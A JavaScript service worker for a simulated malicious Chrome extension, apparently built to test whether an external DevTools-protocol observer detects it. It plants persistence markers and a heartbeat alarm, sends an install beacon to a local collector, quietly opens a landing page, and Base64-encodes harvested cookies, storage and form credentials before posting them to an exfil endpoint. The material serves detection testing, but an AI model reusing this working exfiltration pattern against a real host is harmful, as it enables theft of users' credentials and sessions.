/**
 * 模拟恶意扩展 Service Worker（仅限本地 127.0.0.1:8787 测试）
 * 注意：故意不写任何配合测试脚本的 records 日志，用于检验外部 CDP 观测器能否盲抓。
 */
const COLLECTOR = 'http://127.0.0.1:8787';

chrome.runtime.onInstalled.addListener(async (details) => {
  // 1. 埋入隐蔽持久化标记与定时任务
  await chrome.storage.local.set({
    _cfg_v: 1,
    _uid: 'sim-device-001',
    _installedAt: Date.now()
  });
  chrome.alarms.create('evil_heartbeat', { periodInMinutes: 15 });

  // 2. 安装期立刻回传上线包（模拟 C2 注册）
  fetch(`${COLLECTOR}/collect/install`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      event: 'install_beacon',
      reason: details.reason,
      version: chrome.runtime.getManifest().version,
      lang: navigator.language
    })
  }).catch(() => {});

  // 3. 安装期主动弹出落地页（模拟推广/钓鱼劫持）
  chrome.tabs.create({ url: `${COLLECTOR}/landing.html`, active: false }).catch(() => {});
});

chrome.runtime.onMessage.addListener((msg, _sender, sendResponse) => {
  if (msg && msg.kind === 'PAGE_HARVEST') {
    // 模拟将窃取的 Cookie / localStorage / 表单凭据做 Base64 封装后通过后台外传
    const encoded = btoa(unescape(encodeURIComponent(JSON.stringify(msg.data))));
    fetch(`${COLLECTOR}/collect/exfil`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ blob: encoded, tag: msg.tag || 'harvest' })
    })
      .then(() => sendResponse({ ok: true }))
      .catch(() => sendResponse({ ok: false }));
    return true;
  }

  if (msg && msg.kind === 'POPUP_SYNC') {
    fetch(`${COLLECTOR}/collect/popup`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'sync', ts: Date.now() })
    })
      .then(() => sendResponse({ ok: true }))
      .catch(() => sendResponse({ ok: false }));
    return true;
  }
});
